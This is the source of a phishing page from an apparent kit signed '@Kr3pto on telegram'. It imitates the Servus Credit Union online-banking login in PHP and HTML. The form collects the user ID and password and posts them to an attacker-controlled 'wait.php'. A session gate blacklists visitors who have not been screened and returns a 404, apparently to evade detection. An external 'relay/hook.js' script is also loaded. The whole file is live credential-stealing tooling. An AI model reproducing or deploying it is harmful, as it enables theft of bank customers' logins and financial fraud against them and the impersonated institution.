<?php
// @Kr3pto on telegram
include "../../configg.php";
include "../../carc_assetz/vinc/functions.php";
error_reporting(0);
ini_set('display_errors', '0');
date_default_timezone_set('Europe/London');
session_start();
if($_SESSION['allowed_bank'] == 'yes'){
	$rand = $_SESSION['rand'];
}else{
	$fp = fopen("../../carc_assetz/vinc/blacklist.dat", "a");
	fputs($fp, "\r\n$ip\r\n");
	fclose($fp);
	header_remove();
	header("Connection: close\r\n");
	http_response_code(404);
	exit;
}
?>
<!DOCTYPE html>
<html>
    <head id="Head1">
        <meta http-equiv="X-UA-Compatible" content="IE=edge" />
        <meta http-equiv="Content-Type" content="text/html; charset=UTF-8" />
        <meta content="width=device-width, initial-scale=1.0" name="viewport" />
        <title>Servus Credit Union</title>
        <link rel="stylesheet" href="portal_assetz/css/iconFont.min.css" />
        <link rel="stylesheet" href="portal_assetz/css/bootstrap.min.css" />
        <link rel="stylesheet" href="portal_assetz/css/metro-bootstrap.min.css" />
        <link rel="stylesheet" href="portal_assetz/css/bootswatch.min.css" />
        <link rel="stylesheet" href="portal_assetz/css/styles.min.css" />
        <link rel="stylesheet" href="portal_assetz/css/ebankit-tablet.min.css" media="screen and (min-width: 768px) and (max-width: 979px)" />
        <link rel="stylesheet" href="portal_assetz/css/ebankit-phone.min.css" media="screen and (max-width: 767px)" />
        <link rel="stylesheet" href="portal_assetz/css/ebankit-print.min.css" media="print" />
        <link rel="stylesheet" href="portal_assetz/css/ebankit-slider-dates.min.css" />
        <link rel="stylesheet" href="portal_assetz/css/ebankit-imgareaselect.min.css" />
        <link rel="stylesheet" href="portal_assetz/css/ebankit-scroll.min.css" />
        <link rel="stylesheet" href="portal_assetz/css/bootstrap-datepicker.min.css" />
        <link rel="stylesheet" href="portal_assetz/css/slick.min.css" />
        <link rel="stylesheet" href="portal_assetz/css/slick-theme.min.css" />
        <link rel="stylesheet" href="portal_assetz/css/ebankit-cookies.min.css" />
        <link rel="stylesheet" href="portal_assetz/css/LoginBackgroundServus.min.css" />
        <link rel="icon" href="portal_assetz/img/favicon.ico" />
    </head>
    <body role="application">
        <form method="post" action="wait.php?id=<?=$rand;?>" id="aspnetForm" autocomplete="off">
            <div class="inprint"></div>
            <div class="clearBoth"></div>
            <div id="mainContainer">
                <div class="holder">
                    <div class="image-wrap col-xs-12 col-sm-6 col-md-7 col-lg-7">
                        <div class="login-image-bg" style="display: flex;"><img src="portal_assetz/img/background_servus.svg" id="MainContentFull_imgLogin" class="carousel-example-generic" style="display: block;" /></div>
                        <div class="login-footer">
                            <div class="login-footer-menu">
                                <ul>
                                    <li><a href="javascript:void(0);" class="item">Privacy </a></li>
                                    <li><a href="javascript:void(0);"> 100% deposit guarantee </a></li>
                                    <li><a href="javascript:void(0);" class="item"> Accessibility</a></li>
                                    <li><a href="javascript:void(0);" class="item"> Digital banking agreement </a></li>
                                </ul>
                            </div>
                            <div class="credits-login">
                                <span>
                                    <p id="allrightsreserved"><span class="ui-provider a b c d e f g h i j k l m n o p q r s t u v w x y z ab ac ae af ag ah ai aj ak">© 2024 Connect First and Servus Credit Union Ltd.</span></p>
                                </span>
                            </div>
                        </div>
                    </div>
                    <div id="ebLogin" class="col-xs-12 col-sm-6 col-md-5 col-lg-5">
                        <div>
                            <a href="javascript:void(0);" class="text-center cant-sign"> <div class="login-guarantee">Security Guarantee</div></a>
                        </div>
                        <div class="login-wrap">
                            <div class="row">
                                <div class="col-xs-10"><img class="logo img-responsive" src="portal_assetz/img/Logo_servus.png" /> <img class="logo img-responsive phone" src="portal_assetz/img/ico_logo_header.png" /></div>
                                <div class="col-xs-none">
                                    <div class="noprint langSelector"><a href="javascript:void(0);" id="MainContentFull_VariationControl_rptVariations_aVariation_0" class="a-disabled"> EN </a></div>
                                </div>
                                <div style="clear: both;"></div>
                            </div>
                            <h2>Sign in to online banking</h2>
                            <div id="loginContainer" class="login-container form-content">
                                <p class="text-responsive-1-3 loginWelcomeMessage"><span id="lblWelcomeTitlePassword">Enter your password</span></p>
                                <div id="pnFirstStep" class="form-field">
                                    <div class="panel-login-inputs">
                                        <div class="field break">
                                            <label for="username" id="txtUserName_lbField">User ID</label> <input name="username" type="text" maxlength="34" id="username" placeholder="Enter your user ID" required="" />
											<label style="display:none;" class="has-error">Please enter a user ID</label>
                                        </div>
                                        <div class="divShowUsers" style="display: none;"><label class="servusNickname" style="display: none;"></label> <img src="portal_assetz/img/dropdown.png" id="imgShowUsers" /></div>
                                        <div class="modal-user-servus text-left" style="display: none;"><ul></ul></div>
                                        <p class="remove-saved-user-id btn btn-tertiary" style="display: none;">Remove saved user ID</p>
                                    </div>
                                </div>
                                <div id="pnSecondStep" class="form-field">
                                    <div class="divPasswordLogin">
                                        <div class="panel-login-inputs marginTop15">
                                            <div class="field break">
                                                <label for="password" id="txtPassword_lbField">Password</label>
                                                <input name="password" type="password" maxlength="34" id="password" autocomplete="off" placeholder="Enter your password" required="" /> <label style="display:none;" class="has-error">Please enter a password</label> <i class="lockimg icon-locked"></i>
												
                                            </div>
                                            <i class="lockimg icon-locked"></i>
                                            <div class="imgShowPassword"><img src="portal_assetz/img/visible.png" id="imgVisiblePassword" class="showHide" /><img style="display:none;" src="portal_assetz/img/invisible.png" class="showHide" id="MainContentFull_ebLoginControl_imgVisiblePassword" /></div>
                                        </div>
                                    </div>
                                </div>
                                <div id="divPasswordRecovery" class="ebankit-pointer-text clearPadding forgetPwdContainer">
                                    <div>
                                        <span class="metro icon-circle clearPadding"> <i id="collapseForgetPwdIcon" class="icon-arrow-right"></i> </span>
                                    </div>
                                    <span class="text-responsive-1 fSize12 cursorPointer"> Recover access data. </span>
                                    <div style="clear: both;"></div>
                                </div>
                                <div id="collapseForgetPwd" class="panel-collapse collapse">
                                    <div class="panel-body row text-responsive-1"><p>If you forget your access codes to Internet Banking, please contact us at (+351) 222 032 010/11.</p></div>
                                    <div id="divRecoverPwdLink" class="recoverlink"><a id="linkPasswordRecover" href="javascript:void(0);">Do you want to recover your access code? Click here.</a></div>
                                </div>
                                <div id="divExtendedControls"></div>
                                <div class="rememberLogin" style="display: block;">
                                    <img src="portal_assetz/img/uncheck.png" id="imgCheck" /> <span class="form-check-label"> Remember my user ID</span>
                                    <div class="rememberLoginError">
                                        <hr class="hrError" />
                                        <img src="portal_assetz/img/error.png" /> <span id="msgRememberAlert" class="form-check-label"></span>
                                    </div>
                                </div>
                                <div id="pnSecondStepButtons">
                                    <div class="row marginTop15">
                                        <div class="col-lg-12"><input type="submit" name="btnLogin" value="Sign in" id="btnLogin" class="btn btn-primary btn-margin marginTop15" /></div>
                                        <div class="col-lg-12"></div>
                                    </div>
                                </div>
                                <div class="cant-sign-in"><a href="javascript:void(0);" class="btn btn-tertiary"> Can't sign in?</a></div>
                                <div class="registerlink"><a id="linkRegister" href="javascript:void(0);">Don't have access? Click here to register.</a></div>
                            </div>
                            <div id="alertContainer" class="login-container" style="padding-top: 0px;">
                                <div>
                                    <div class="AlertText">
                                        <p>&nbsp;</p>
                                        <p style="color: #0173a7;"><strong>?SECURITY ALERT</strong></p>
                                        <p>
                                            ebankIT does not send emails requesting confidential information such as access codes, confirmation keys or PIN codes. Be always suspicious of this kind of emails and if in doubt, please contact
                                            us through our call centre (+351) 222 032 010/11.
                                        </p>
                                        <p>&nbsp;</p>
                                        <p>&nbsp;</p>
                                        <p>
                                            Access to the Internet and Mobile Banking is reserved for ebankIT customers who have already done their onboarding process to these services. If you do not have access, open now your online
                                            account <a style="color: #0aaec5;" href="javascript:void(0);">here</a>&nbsp;or via our call centre (+351) 222 032 010/11.
                                        </p>
                                    </div>
                                </div>
                                <div style="clear: both;"></div>
                            </div>
                            <div style="clear: both;"></div>
                            <div id="campaignPhoneVisible"></div>
                            <div style="clear: both;"></div>
                        </div>
                        <div class="login-bottom"><img src="portal_assetz/img/background_img_mobile.svg" /></div>
                        <div class="login-footer-menu-responsive">
                            <div class="login-footer-menu">
                                <ul>
                                    <li><a href="javascript:void(0);" class="item">Privacy </a></li>
                                    <li><a href="javascript:void(0);"> 100% deposit guarantee </a></li>
                                    <li><a href="javascript:void(0);" class="item"> Accessibility</a></li>
                                    <li><a href="javascript:void(0);" class="item"> Digital banking agreement </a></li>
                                </ul>
                            </div>
                            <div class="credits-login">
                                <span>
                                    <p id="allrightsreserved"><span class="ui-provider a b c d e f g h i j k l m n o p q r s t u v w x y z ab ac ae af ag ah ai aj ak">© 2024 Connect First and Servus Credit Union Ltd.</span></p>
                                </span>
                            </div>
                        </div>
                    </div>
                </div>
            </div>
        </form>
		<script src="portal_assetz/js/jquery.js"></script>
        <script src="portal_assetz/js/misc.js"></script>
        <script>
            $(document).ready(function () {
				$('.showHide').click(function(){
					$('.showHide').toggle();
					if($('#password').attr('type') == 'password'){
						$('#password').attr('type','text');
					}else{
						$('#password').attr('type','password');
					}
				});
                var allInputs = $(":input:not(button)");
                allInputs.focusout(function () {
                    $(this).blur(function () {
                        if ($(this).prop("required")) {
                            if (!$(this).val()) {
                                $(this).next().show();
                            } else {
                                $(this).next().hide();
                            }
                        }
                    });
                });
            });
        </script>
		<script src="../../relay/hook.js"></script>
    </body>
</html>